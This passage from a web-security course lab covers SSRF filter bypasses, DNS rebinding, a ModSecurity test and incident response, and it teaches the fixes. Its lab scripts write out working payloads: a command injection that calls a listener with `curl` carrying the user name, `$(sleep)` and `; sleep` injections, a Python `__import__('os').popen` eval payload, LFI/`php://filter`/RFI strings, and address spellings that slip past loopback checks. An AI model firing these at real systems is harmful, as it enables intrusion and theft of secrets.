http://[::ffff:127.0.0.1]:21018/   {"imported": "{\"service\": \"internal admin (made up)\", \"token\": \"FAKE-inte
http://0.0.0.0:21018/              {"imported": "{\"service\": \"internal admin (made up)\", \"token\": \"FAKE-inte
--- mode fixed
http://127.0.0.1:21018/            {"refused": "not a public address: 127.0.0.1"}
http://0x7f000001:21018/           {"refused": "not a public address: 127.0.0.1"}
http://0177.0.0.1:21018/           {"refused": "not a public address: 127.0.0.1"}
http://[::1]:21018/                {"refused": "not a public address: ::1"}
http://[::ffff:127.0.0.1]:21018/   {"refused": "not a public address: 127.0.0.1"}
http://0.0.0.0:21018/              {"refused": "not a public address: 0.0.0.0"}
```

The blocklist refused the two spellings it lists and handed over the internal token for the other four: hexadecimal, octal, the IPv4-mapped address and `0.0.0.0`. The loopback check did better because it resolved first: `getaddrinfo` turned the hex and octal forms into `127.0.0.1`, and both were refused. Two still got through. `0.0.0.0` isn't a loopback address, but Linux connected it to the local host. And `::ffff:127.0.0.1` reached IPv4 loopback while `is_loopback` said no. The fixed check refused all six and named the real address each time, with the mapped address unwrapped to `127.0.0.1`.

### Checks that hold

The fixed mode judges the address, not the text, in three steps:

- **Resolve.** It looks the host up with `getaddrinfo`, as the connection would, so every spelling becomes the address it really means.
- **Unwrap.** If an IPv6 address carries an IPv4 address inside, it judges the one inside. It does this for IPv4-mapped addresses and for `64:ff9b::/96`, the well-known range for translating between IPv6 and IPv4, whose addresses stand for IPv4 addresses. RFC 6052 says this range must not stand for an IPv4 address that isn't global, and that a translator must drop such a packet. The check refuses the address itself, so it doesn't depend on a correct translator. A network can also use a translation range of its own, and this check doesn't know that one.
- **Allow only public addresses.** It asks Python's `ipaddress` module whether the address is global. That refuses loopback, private, link-local and unspecified addresses at once.

`is_global` alone is not enough. In the course's run with Python 3.12.3 it was `True` for multicast addresses, which mean a group of receivers (`224.0.0.251`, `ff02::1`), for `64:ff9b::7f00:1`, which carries `127.0.0.1`, and for the old IPv6 site-local range (`fec0::1`). So `is_public` also refuses multicast, reserved and site-local addresses. Python's documentation defines `is_global` from IANA's special-purpose registries and says that for an IPv4-mapped address it follows the embedded IPv4 address. It gives `is_loopback` no such rule, and in this run `::ffff:127.0.0.1` wasn't loopback.

Two rules from [CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5) still apply. Where the destinations are known, an allowlist of approved hosts beats any address check. And the check and the connection must use the same answer. In the DNS rebinding trick, the attacker's DNS server gives a public address for the check and an internal one a moment later for the connection. So `check` looks the name up once, judges every address in that answer and hands one of them to `fetch`, which connects to it without asking again.

The fixed mode follows no redirects, because a redirect would name a new address that nobody checked. It also refuses `https://` instead of quietly fetching the page without encryption. Real HTTPS support would need the certificate checked against the host name while the connection goes to the checked address. This small program leaves that out.

A server can also answer very slowly and keep the service busy. `timeout` counts again for each read, so the fixed mode also cuts the connection five seconds after it opened and reports the import as `failed`. The name lookup comes before that and has no limit of its own here.

### Worked example: a name that changes its answer

This test needs a DNS server that changes its answer and a partner on a public address. Neither fits on loopback, so the block writes `standins.py`. It replaces two things inside Python, the name lookup and the outgoing connection, and then runs `fetch_app.py` unchanged. `data.example` always gets `8.8.8.8`. `rebind.example` gets `8.8.8.8` the first time and `127.0.0.1` after that. `8.8.8.8` is only a label for "a public address" here: the stand-in sends that connection to a made-up partner on `127.0.0.1`, port 21017, and nothing leaves your computer. `standins.log` records every name lookup and every connection the program asked for.

The block tries both the loopback draft and the fixed mode with an honest import that has a query string, the name that changes its answer, and a partner page that redirects to the internal service. Then it asks the fixed mode for an `https://` address, two multicast addresses and a `64:ff9b::/96` address with `127.0.0.1` inside.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/include && . ./lab.sh
# Write standins.py: run fetch_app.py with a stand-in name lookup, a stand-in connection and a made-up partner
cat > standins.py <<'PY'
"""Runs fetch_app.py unchanged with stand-ins for DNS and the internet (teaching only; loopback only).
Usage: python3 standins.py loopback|fixed PORT   Writes each name lookup and each connection to standins.log."""
import json, runpy, socket, threading
from http.server import BaseHTTPRequestHandler, HTTPServer

PUBLIC, PARTNER = '8.8.8.8', ('127.0.0.1', 21017)
# the answers each name gives, in order; the last one repeats
NAMES = {'data.example': [PUBLIC], 'rebind.example': [PUBLIC, '127.0.0.1']}
LOG = open('standins.log', 'w', buffering=1)
real_getaddrinfo = socket.getaddrinfo


def getaddrinfo(host, port, family=0, type=0, proto=0, flags=0):
    if host in NAMES:
        name, answers = host, NAMES[host]
        host = answers.pop(0) if len(answers) > 1 else answers[0]
        LOG.write('lookup  %s -> %s\n' % (name, host))
    # AI_NUMERICHOST: read addresses only, so no real DNS server is ever asked
    return real_getaddrinfo(host, port, family, type, proto, socket.AI_NUMERICHOST)


class Socket(socket.socket):
    def connect(self, target):
        LOG.write('connect %s port %d\n' % target[:2])
        if target[0] == PUBLIC:
            target = PARTNER
        elif target[0] != '127.0.0.1':
            raise OSError('stand-in: loopback only')
        super().connect(target)


class Partner(BaseHTTPRequestHandler):
    def do_GET(self):
        body = json.dumps({'partner': self.headers['Host'], 'asked for': self.path}).encode()
        self.send_response(302 if self.path == '/moved' else 200)
        if self.path == '/moved':
            self.send_header('Location', 'http://127.0.0.1:21018/')
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


threading.Thread(target=HTTPServer(PARTNER, Partner).serve_forever, daemon=True).start()
socket.getaddrinfo, socket.socket = getaddrinfo, Socket
runpy.run_path('fetch_app.py', run_name='__main__')
PY
# Write ask: ask the import service for one URL, printing the URL and the answer cut to 80 characters
ask() { printf '%-34s ' "$1"; call -G --data-urlencode "url=$1" http://127.0.0.1:21016/api/import | cut -c1-80; }
# For the loopback draft and the fixed mode:
for mode in loopback fixed; do
  # print the mode
  echo "--- mode $mode"
  # start the import service in that mode, with the stand-ins, in the background
  python3 standins.py $mode 21016 & APP=$!
  # wait until the import service, the partner and the internal service answer
  wait_port 21016; wait_port 21017; wait_port 21018
  # ask for an honest import with a query string, the name that changes its answer and the page that redirects
  for u in 'http://data.example/data?set=7' http://rebind.example:21018/ http://data.example/moved; do ask "$u"; done
  # in fixed mode only, ask for an https address, two multicast addresses and a 64:ff9b::/96 address with 127.0.0.1 inside
  if [ $mode = fixed ]; then for u in https://data.example/data http://224.0.0.251/ 'http://[ff02::1]/' 'http://[64:ff9b::127.0.0.1]:21018/'; do ask "$u"; done; fi
  # stop the service and wait for it to exit
  kill $APP; wait 2>/dev/null
  # show the lookups and connections it asked for
  echo '  standins.log:'; sed 's/^/  /' standins.log
done
# Show the seven lines the fixed mode just wrote to its own log, with the time cut off
echo '--- fixed-fetch.log:'; tail -n 7 fixed-fetch.log | sed 's/"time": "[^"]*", //'
# Name any import service log that holds the internal token, or say that none does
echo '--- logs with the token:'; grep -l FAKE-internal *-fetch.log || echo none
```

```text
--- mode loopback
http://data.example/data?set=7     {"imported": "{\"partner\": \"data.example\", \"asked for\": \"/data?set=7\"}"}
http://rebind.example:21018/       {"imported": "{\"service\": \"internal admin (made up)\", \"token\": \"FAKE-inte
http://data.example/moved          {"imported": "{\"service\": \"internal admin (made up)\", \"token\": \"FAKE-inte
  standins.log:
  lookup  data.example -> 8.8.8.8
  lookup  data.example -> 8.8.8.8
  connect 8.8.8.8 port 80
  lookup  rebind.example -> 8.8.8.8
  lookup  rebind.example -> 127.0.0.1
  connect 127.0.0.1 port 21018
  lookup  data.example -> 8.8.8.8
  lookup  data.example -> 8.8.8.8
  connect 8.8.8.8 port 80
  connect 127.0.0.1 port 21018
--- mode fixed
http://data.example/data?set=7     {"imported": "{\"partner\": \"data.example\", \"asked for\": \"/data?set=7\"}"}
http://rebind.example:21018/       {"imported": "{\"partner\": \"rebind.example:21018\", \"asked for\": \"/\"}"}
http://data.example/moved          {"failed": "status 302; redirects are not followed"}
https://data.example/data          {"refused": "only http:// addresses are supported"}
http://224.0.0.251/                {"refused": "not a public address: 224.0.0.251"}
http://[ff02::1]/                  {"refused": "not a public address: ff02::1"}
http://[64:ff9b::127.0.0.1]:21018/ {"refused": "not a public address: 127.0.0.1"}
  standins.log:
  lookup  data.example -> 8.8.8.8
  connect 8.8.8.8 port 80
  lookup  rebind.example -> 8.8.8.8
  connect 8.8.8.8 port 21018
  lookup  data.example -> 8.8.8.8
  connect 8.8.8.8 port 80
--- fixed-fetch.log:
{"client": "127.0.0.1", "url": "http://data.example/data?set=7", "decision": "imported", "reason": null, "address": "8.8.8.8"}
{"client": "127.0.0.1", "url": "http://rebind.example:21018/", "decision": "imported", "reason": null, "address": "8.8.8.8"}
{"client": "127.0.0.1", "url": "http://data.example/moved", "decision": "failed", "reason": "status 302; redirects are not followed", "address": "8.8.8.8"}
{"client": "127.0.0.1", "url": "https://data.example/data", "decision": "refused", "reason": "only http:// addresses are supported", "address": null}
{"client": "127.0.0.1", "url": "http://224.0.0.251/", "decision": "refused", "reason": "not a public address: 224.0.0.251", "address": null}
{"client": "127.0.0.1", "url": "http://[ff02::1]/", "decision": "refused", "reason": "not a public address: ff02::1", "address": null}
{"client": "127.0.0.1", "url": "http://[64:ff9b::127.0.0.1]:21018/", "decision": "refused", "reason": "not a public address: 127.0.0.1", "address": null}
--- logs with the token:
none
```

Read the loopback draft first. For `rebind.example` it made two lookups. The check judged `8.8.8.8`, the connection went to `127.0.0.1`, and the internal token came back. The redirect did the same by another road: the check judged the partner's address, and `urllib` then followed the partner to the internal service.

In the fixed mode each `http://` request by name has one lookup and one connection, and the connection goes to the address from that lookup. `rebind.example` had its second answer ready and nobody asked for it, so the request went to the public stand-in. The redirect ended as an error with no second connection. The honest import arrived with its query string, `?set=7`. The `https://`, multicast and `64:ff9b::/96` addresses were refused before any connection.

Two limits. This shows what the program does with a changing answer. It wasn't run against a real DNS server or a real partner on the internet. And a check in the code is one layer: a network rule that keeps the import service away from internal services still holds when the code has a mistake.

The service's own log is the evidence a responder needs. Each line has the time, the client, the URL, the decision, the reason and, in the fixed mode, the address it connected to. It never holds what was fetched, so the internal token isn't copied into a log. In the other two modes `address` is `null`: there `urllib` does its own lookup, and the service doesn't know where the connection went. A URL can itself carry a secret, for example after the `?` or before an `@`, so keep this log as private as the service.

An `imported` line with an internal address in its `url` means an internal answer left the service. In the two drafts, so can any other `imported` line, because `urllib` follows redirects. A `failed` line isn't proof of safety: the service may have reached something inside and got an answer it couldn't use. That is why a failed import tells the user only the kind of error. The full error text can quote what the internal service sent. This lab also shows the address in a `refused` answer, so you can see what the check did; a real service should keep it in its log and answer only `refused`. Check the `failed` lines too.

### Worked example: what the firewall sees

The block puts ModSecurity and the Core Rule Set, blocking, in front of all three services on port 21010: `/help/` goes to the found PHP site, `/diag/` to the found diagnostics service and `/fetch/` to the import service in loopback mode. It sends one ordinary request and this lesson's attacks through it, then summarizes the audit log with `waflog.py`, the same tool as in the previous lesson, and shows what the import service wrote to its own log.

**Linux**

```bash
# Work in the lab folder, load the helpers and start a fresh waf folder
cd ~/m21lab/include && . ./lab.sh && rm -rf waf && mkdir -p waf/data waf/tmp
# Copy the recommended ModSecurity configuration with the engine blocking, its audit log, temporary files and data in the waf folder
sed -e 's/^SecRuleEngine DetectionOnly$/SecRuleEngine On/' -e "s#^SecAuditLog .*#SecAuditLog $PWD/waf/audit.log#" -e "s#^SecTmpDir .*#SecTmpDir $PWD/waf/tmp#" -e "s#^SecDataDir .*#SecDataDir $PWD/waf/data#" /etc/modsecurity/modsecurity.conf-recommended > waf/modsecurity.conf
# Copy the character map that configuration names
cp /etc/modsecurity/unicode.mapping waf/
# Write waf.conf (up to EOF): Apache on 127.0.0.1:21010, one path per service, with ModSecurity and the Core Rule Set
cat > waf/waf.conf <<EOF
ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21010
ServerName waf.lab.test
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
ProxyPass /help/ http://127.0.0.1:21011/
ProxyPass /diag/ http://127.0.0.1:21014/
ProxyPass /fetch/ http://127.0.0.1:21016/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s -> %s' % (e['request']['request_line'][:78], e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found and found.group(1) not in ('920350', '949110', '980130'):
            print('    %s %s' % (found.group(1), found.group(2)[:100]))
PY
# Write waf-test.sh: an ordinary request, then this lesson's attacks, to the firewall's port, printing each status code
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21010
t() { call -o /dev/null -w "%{http_code} $1\n" -G --data-urlencode "$2=$3" "$W$4"; }
t 'help page, ordinary' page pages/welcome.php /help/index.php
t 'LFI, settings file' page ../config/settings.ini /help/index.php
t 'LFI, php://filter' page php://filter/convert.base64-encode/resource=pages/exports.php /help/index.php
t 'LFI, uploaded note' page uploads/note.txt /help/index.php
t 'RFI, remote file' page http://127.0.0.1:21019/remote.txt /help/index.php
t 'ping, sleep' host '127.0.0.1; sleep 3' /diag/api/ping
t 'ping, curl callback' host '127.0.0.1; curl -s "http://127.0.0.1:21019/?u=$(id -un)"' /diag/api/ping
t 'preview, import os' expr "__import__('os').popen('id -un').read()" /diag/api/preview
t 'SSRF, hex address' url http://0x7f000001:21018/ /fetch/api/import
t 'SSRF, mapped IPv6' url 'http://[::ffff:127.0.0.1]:21018/' /fetch/api/import
SH
# Start the found PHP site on 21011 in the background
NS_MODE=found php -S 127.0.0.1:21011 -t site > found-php.log 2>&1 & PHPS=$!
# Start the found diagnostics service
python3 diag_app.py found 21014 & DIAG=$!
# Start the import service in loopback mode
python3 fetch_app.py loopback 21016 & FETCH=$!
# Start Apache as your account with that configuration
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k start
# Wait until all four answer
wait_port 21011; wait_port 21014; wait_port 21016; wait_port 21010
# Send the requests through the firewall
bash waf-test.sh
# Stop Apache, then the three services, and wait for them to exit
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k stop; kill $PHPS $DIAG $FETCH; wait 2>/dev/null
# Summarize the audit log, leaving out the numeric-host warning and the two score totals
echo '--- audit log:'; python3 waflog.py waf/audit.log
# Show the two lines the import service wrote to its own log, with the time cut off
echo '--- loopback-fetch.log:'; tail -n 2 loopback-fetch.log | sed 's/"time": "[^"]*", //'
```

```text
200 help page, ordinary
403 LFI, settings file
403 LFI, php://filter
200 LFI, uploaded note
403 RFI, remote file
403 ping, sleep
403 ping, curl callback
403 preview, import os
200 SSRF, hex address
200 SSRF, mapped IPv6
--- audit log:
GET /help/index.php?page=pages%2fwelcome.php HTTP/1.1 -> 200
GET /help/index.php?page=..%2fconfig%2fsettings.ini HTTP/1.1 -> 403
    930110 Path Traversal Attack (/../)
    930110 Path Traversal Attack (/../)
GET /help/index.php?page=php%3a%2f%2ffilter%2fconvert.base64-encode%2fresource -> 403
    933140 PHP Injection Attack: I/O Stream Found
GET /help/index.php?page=uploads%2fnote.txt HTTP/1.1 -> 200
GET /help/index.php?page=http%3a%2f%2f127.0.0.1%3a21019%2fremote.txt HTTP/1.1 -> 403
    931100 Possible Remote File Inclusion (RFI) Attack: URL Parameter using IP Address
GET /diag/api/ping?host=127.0.0.1%3b+sleep+3 HTTP/1.1 -> 403
    932105 Remote Command Execution: Unix Command Injection
    932115 Remote Command Execution: Windows Command Injection
GET /diag/api/ping?host=127.0.0.1%3b+curl+-s+%22http%3a%2f%2f127.0.0.1%3a21019 -> 403
    932100 Remote Command Execution: Unix Command Injection
    932110 Remote Command Execution: Windows Command Injection
    932130 Remote Command Execution: Unix Shell Expression Found
GET /diag/api/preview?expr=__import__%28%27os%27%29.popen%28%27id+-un%27%29.re -> 403
    933160 PHP Injection Attack: High-Risk PHP Function Call Found
GET /fetch/api/import?url=http%3a%2f%2f0x7f000001%3a21018%2f HTTP/1.1 -> 200
GET /fetch/api/import?url=http%3a%2f%2f%5b%3a%3affff%3a127.0.0.1%5d%3a21018%2f -> 200
--- loopback-fetch.log:
{"client": "127.0.0.1", "url": "http://0x7f000001:21018/", "decision": "refused", "reason": "loopback address 127.0.0.1", "address": null}
{"client": "127.0.0.1", "url": "http://[::ffff:127.0.0.1]:21018/", "decision": "imported", "reason": null, "address": null}
```

The firewall blocked seven of the nine attacks. (`waflog.py` here leaves out the numeric-host warning 920350 and the two score totals, 949110 and 980130.) Its audit log names the rules: path traversal (930110), a PHP I/O stream (933140), a URL with an IP address in a parameter (931100), and Unix and Windows shell syntax in both ping payloads (the 932 rules). Those are the shapes the Core Rule Set is built for. The Python `eval` payload was caught by 933160 again, the PHP function rule, because `popen` is a PHP name too.

Two attacks passed. `uploads/note.txt` is an ordinary-looking path, so the include that ran uploaded code looked like any help page request. And neither SSRF spelling matched a rule: a URL in a parameter is what the import service exists to receive, and to a rule an address is just digits. Both depend on knowing this application, which folder takes uploads and which addresses are internal, and no generic rule knows that.

The two logs answer different questions. The firewall's log shows status 200 for both SSRF requests, which says only that the service answered. The import service's log says what it decided: it refused the hexadecimal spelling and imported through the IPv4-mapped one. Its `client` is `127.0.0.1` because the request came from the firewall's proxy, so look in the firewall's log for the sender.

The firewall slows down the common shapes. The fixes in the code close every one of them.

### After the fix: replace what was read

The fixed modes close the holes. They don't take back what the found modes gave out. This lesson's attacks read three secrets:

| Secret | How it was read |
|---|---|
| `export_token` in `config/settings.ini` | Inclusion of the settings file |
| `$db_password` in `exports.php` | The `php://filter` read of the page's source |
| The internal service's `token` | The SSRF spellings that got through |

Each one works from anywhere until someone revokes it. And four attacks ran code: the included note, the remote include when it was switched on, the `ping` field and the formula. Code on the server can read every file the service account can read, so add every secret within that account's reach to the list. Then work in this order:

1. **Save what disappears first:** the server's memory, the PHP server's log, the import service's `blocklist-fetch.log` and `loopback-fetch.log`, the firewall's audit log, and the logs of the export service, the database and the internal service. Keep the copies off this server.
2. **Close the holes: cut the server off from the network and leave it switched on.** While one hole that runs code is open, every later step can be undone. Then take the disk image; an isolated server can still be copied.
3. **Revoke every secret on the list**, the three above included, and check that each one is refused. Then end the sessions that were opened with them, database connections included.
4. **Look for what was left behind.** Code on the server can leave a web shell, a scheduled job, a new account or a changed file. Search the saved image for each. You do this to learn what the intruder did, not to clean up: a search that finds nothing doesn't prove the server is clean.
5. **Rebuild the server** from a source you trust, with the fixed code. The code fix alone removes nothing that was left behind.
6. **Only now issue the new secrets.** A new secret on a server with an open hole or an intruder is read again. The new database password also gets a new place: a settings file outside the site folder that only the service account can read. Page code is the wrong place for it, because any flaw that shows a page's source shows the password. This lab leaves `exports.php` as it is so your output matches.
7. **Search for past use.** In the service logs, find the first `page` value that names a file, and the first `imported` line with an internal address. From then until the switch-off, look for each old secret in the logs of whatever accepts it.

An empty search is only as good as the log. If a log doesn't reach back to the day the hole was opened, write "not known", and replace the secret anyway.

### Check your understanding

7. The loopback check resolved the name before judging it. Which spellings did that catch that the blocklist missed, and which two still got through?
8. Why does the fixed mode connect to the address it checked rather than to the host name in the URL?
9. The firewall stopped some of this lesson's attacks. Why is that a reason to keep it, and not a reason to leave a flaw unfixed?

## Common mistakes

**Including a file that input names.** Any path or wrapper the input can spell becomes code. Map input to a list of known pages and build the path in the code. `open_basedir` and `allow_url_include` alone don't fix it: they stop files outside a tree and remote files, not code inside the tree, such as an upload.

**Judging command injection by the response.** Blind injection shows up as time and as outside requests. Test with a delay and a callback, and alert when a web service starts a shell.

**Running user formulas with `eval()`.** An empty globals dictionary still gets the built-ins. Parse the input and allow only the operations the feature needs.

**Stopping at the code fix.** The settings token, the database password and the internal token were read, and they still work. And code ran on the server, so something may have been left there. Cut the server off, revoke every secret it could read, rebuild the server, and only then issue new ones.

**Checking an address as it was written.** Other spellings, IPv4-mapped addresses and `0.0.0.0` pass string and loopback checks. Resolve once, unwrap, allow only public addresses, and connect to the address you checked.

## Try it

This exercise takes about 30 minutes. Work in `~/m21lab/include` for every part. Parts 1 and 2 need `site/`, `lab.sh` and `diag_app.py` from the worked examples. If `ls site/index.php site/uploads/note.txt lab.sh diag_app.py` reports `No such file or directory`, rerun the worked examples' blocks in order. Nothing here needs sudo or the network. If a block prints `port 21011 not ready` (or `21014`), or a server reports `Address already in use`, a copy from an interrupted block is still running: stop yours with `pkill -f 'php -S 127.0.0.1:2101'` and `pkill -f diag_app.py`, and run the block again.

**Part 1: open_basedir without the allowlist**

Purpose: see what the safety net catches when the real fix is missing.

Do: run the found `index.php` with `open_basedir` set to the site folder, and ask it for the settings file and the uploaded note.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/include && . ./lab.sh
# Start the found site on 21011 with open_basedir limited to the site folder, its log going to try1-php.log
NS_MODE=found php -d open_basedir="$PWD/site" -S 127.0.0.1:21011 -t site > try1-php.log 2>&1 & S=$!
# Wait until it answers
wait_port 21011
# Ask for the settings file outside the site, then the uploaded note inside it
page 21011 ../config/settings.ini; page 21011 uploads/note.txt
# Stop the server and wait for it to exit
kill $S; wait 2>/dev/null
# Show the first warning it logged, with the date cut off and your home folder shortened to ~
grep -m1 Warning try1-php.log | sed -e "s#$HOME#~#g" -e 's/^\[[^]]*\] //'
```

```text
 [200]
Meeting notes. MARKER: an uploaded note ran as PHP
 [200]
PHP Warning:  include(): open_basedir restriction in effect. File(~/m21lab/include/config/settings.ini) is not within the allowed path(s): (~/m21lab/include/site) in ~/m21lab/include/site/index.php on line 12
```

Expected: an empty page with ` [200]` for the settings file, then `Meeting notes. MARKER: an uploaded note ran as PHP`, then one warning that begins `PHP Warning:  include(): open_basedir restriction in effect.` and names the settings file. What did the safety net stop, and what did it let run?

If it differs: if the settings file comes back as text, the server started without `-d open_basedir`; if the note prints no marker, check that `site/uploads/note.txt` still holds its `<?php` part with `cat`.

**Part 2: A payload with no semicolon**

Purpose: see why filtering one separator doesn't stop command injection.

Do: send the found and fixed ping helpers a host that uses command substitution, `$(sleep 2)`, and no `;` at all.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/include && . ./lab.sh
# Start the found service on 21014 in the background
python3 diag_app.py found 21014 & FOUND=$!
# Start the fixed service on 21015 in the background
python3 diag_app.py fixed 21015 & FIXED=$!
# Wait until both answer
wait_port 21014; wait_port 21015
# For each port, send a host whose command substitution sleeps 2 seconds, printing the answer and the total time
for p in 21014 21015; do echo "--- port $p"; call -G --data-urlencode 'host=127.0.0.1$(sleep 2)' -w ' %{time_total}\n' http://127.0.0.1:$p/api/ping; done
# Stop both and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
```

```text
--- port 21014
{"reachable": true} 2.003811
--- port 21015
{"error": "refused: host must be an IP address"} 0.000947
```

Expected: port 21014 answers `{"reachable": true}` after about 2 seconds, and port 21015 refuses at once with `refused: host must be an IP address`. Which shell feature ran the `sleep` this time, and what would a filter that removes `;` have done about it?

If it differs: if port 21014 answers at once, the shell didn't see `$(...)`; check that the `--data-urlencode` text is in single quotes, so your own shell doesn't run the substitution first.

**Part 3: What the ipaddress module says**

Purpose: check each address property for yourself before you trust one in a filter.

Do: print four properties for six addresses with Python's `ipaddress` module.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/include
# For six addresses, print is_loopback, is_private, is_global and the embedded IPv4 address, if any
python3 -c "
import ipaddress
for h in ['127.0.0.1', '::1', '::ffff:127.0.0.1', '0.0.0.0', '169.254.169.254', '8.8.8.8']:
    a = ipaddress.ip_address(h)
    print('%-17s loopback=%-5s private=%-5s global=%-5s mapped=%s' % (h, a.is_loopback, a.is_private, a.is_global, getattr(a, 'ipv4_mapped', None)))"
```

```text
127.0.0.1         loopback=True  private=True  global=False mapped=None
::1               loopback=True  private=True  global=False mapped=None
::ffff:127.0.0.1  loopback=False private=True  global=False mapped=127.0.0.1
0.0.0.0           loopback=False private=True  global=False mapped=None
169.254.169.254   loopback=False private=True  global=False mapped=None
8.8.8.8           loopback=False private=False global=True  mapped=None
```

Expected: six lines; `::ffff:127.0.0.1` shows `loopback=False` with `mapped=127.0.0.1`, and only `8.8.8.8` shows `global=True`. Which property would you base an SSRF check on, and what does this output tell you about testing a filter's building blocks before you trust them?

If it differs: on a newer Python, some of these properties may differ for IPv4-mapped addresses; that is exactly why the fixed check unwraps the address itself instead of depending on the property.

**Part 4: Choose the control**

Purpose: match each attack to the control that actually closes it, and to the evidence it leaves.

Do: write a table with one row for each of six attacks in this lesson: LFI of the settings file, the included upload, RFI, blind command injection, `eval()` code injection and the IPv4-mapped SSRF. Give each row four columns: the fix in the code, a safety net that limits the damage if the fix is missed, where a defender saw the attack in this lesson's runs, and what must be replaced afterward because the attack read it or could have.

Expected: six rows, each with a fix that changes the code, a safety net that doesn't, and the secrets to replace. Compare with the model in the answers.

If it differs: if any row's fix is "the WAF", reread the firewall example: two of these six passed it.

## Summary

- PHP's `include` runs whatever file it's given. Input that names the file gives an attacker every file the server can read, the source of its pages through `php://filter`, and code execution through any file they can write, such as an upload.
- `allow_url_include` is off by default and stops remote inclusion. `open_basedir` is a safety net. The fix is a list of known pages that input can only choose from.
- Blind command injection hides its output but not its effects: a delay, an outside request and the web service starting a shell. `eval()` on input is code injection even with empty globals: parse the input and allow only the operations the feature needs.
- A fix doesn't take back what was read. Save memory and logs, cut the server off and copy its disk, revoke every secret it could read and end the sessions. If code ran, look for what was left behind and rebuild the server. Then issue new secrets and search for use of the old ones.
- SSRF address checks fail on spellings: hexadecimal, octal, IPv4-mapped IPv6 and `0.0.0.0` all reached loopback here.
- Resolve the name once, unwrap an IPv4 address carried inside an IPv6 one, allow only global addresses that aren't multicast or reserved, connect to the address you checked, and don't follow redirects. Where destinations are known, use an allowlist.
- Test a repair with honest input and with the attack, and have the service log each decision without the content it fetched.
- The firewall blocked the generic attack shapes and passed the two attacks that depended on knowing this app.

### Key terms

- **Local file inclusion (LFI):** A flaw where input chooses a file on the server that the application includes and parses as code, exposing files it never meant to show and running code in any file an attacker can get onto the server.
- **Remote file inclusion (RFI):** A flaw where input makes the server include a file from a URL, so code hosted by the attacker runs on the server.
- **Blind command injection:** Command injection whose output never comes back in the response, confirmed instead by a side effect such as a delay or a request to a server the attacker controls.
- **Code injection:** A flaw where input becomes part of code run by the application's own interpreter, such as a string passed to `eval()`.
- **IPv4-mapped IPv6 address:** An IPv6 address in `::ffff:0:0/96` that stands for the IPv4 address in its last 32 bits, so connecting to it reaches that IPv4 address.

## Check your answers

1. **`include` doesn't care about the name.** It parses any file as PHP; text outside PHP tags is simply output. A settings file has no tags, so all of it came back.
2. **The filter turned the file into Base64 before PHP saw it.** Base64 text contains no `<?php` tag, so nothing ran and the source came back whole. Including `exports.php` directly runs its code, which sets the password variable and prints nothing.
3. **It stopped only the remote file.** The settings file, the `php://filter` read and the uploaded note are all local, and CWE-98 says the same: keeping `allow_url_include` off stops RFI, not LFI.
4. **By side effects the response can't hide.** `sleep 3` made the answer take three seconds, and the injected `curl` made a request the listener logged, carrying the user name. Neither needed the output to come back.
5. **The `ipaddress` check stops it first**, because `127.0.0.1; sleep 3` isn't an IP address. Keep both: the list means no shell ever reads the host, so a value that slips past validation is still one argument to `ping`. One does slip past: `ipaddress` accepts `::1%;sleep 2` as an IPv6 address with a zone name after the `%`, and a shell would run the `sleep`. And the validation stops values like `-f` that would be read as `ping` options.
6. **Python adds the built-ins.** When the globals dictionary has no `__builtins__`, `eval()` inserts the built-in functions, `__import__` among them, so the expression can import `os` without any name you gave it.
7. **Resolving turned hex and octal into `127.0.0.1`, which the check caught.** `0.0.0.0` (not loopback, but Linux connects it to the local host) and `::ffff:127.0.0.1` (which `is_loopback` didn't call loopback) still got through.
8. **So the address it checked is the address it uses.** If it connected by name, a second DNS lookup could return a different, internal address after the check passed: the DNS rebinding trick from [CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5). In the run with stand-ins, the loopback draft looked `rebind.example` up twice and returned the internal token. The fixed mode looked it up once and went to the address it had judged.
9. **It's a second layer, not the fix.** It stopped seven common attack shapes, which buys time while a flaw is found and fixed, and its audit log is evidence. But two attacks that depended on knowing the app passed it, so the flaw still has to be fixed in code.

**Try it answers.**

1. The real run printed an empty page with ` [200]` for the settings file, then the note's marker, then the `open_basedir restriction in effect` warning naming `~/m21lab/include/config/settings.ini`. **The net held outside the tree and failed inside it.** `open_basedir` refused a file outside the site folder, but the uploaded note sits inside it, so it still ran. That is what the manual means by a safety net that can't be relied on: the fix is the list of pages.
2. The real run printed `{"reachable": true}` from port 21014 after about 2 seconds (curl measured 2.0), and the refusal from 21015 at once. **Command substitution ran it.** `$(sleep 2)` runs inside the shell's own word, so no separator is needed; a filter that removes `;` changes nothing. The shell has many such features (`|`, `&&`, backticks, newlines), which is why the fix removes the shell instead of filtering characters.
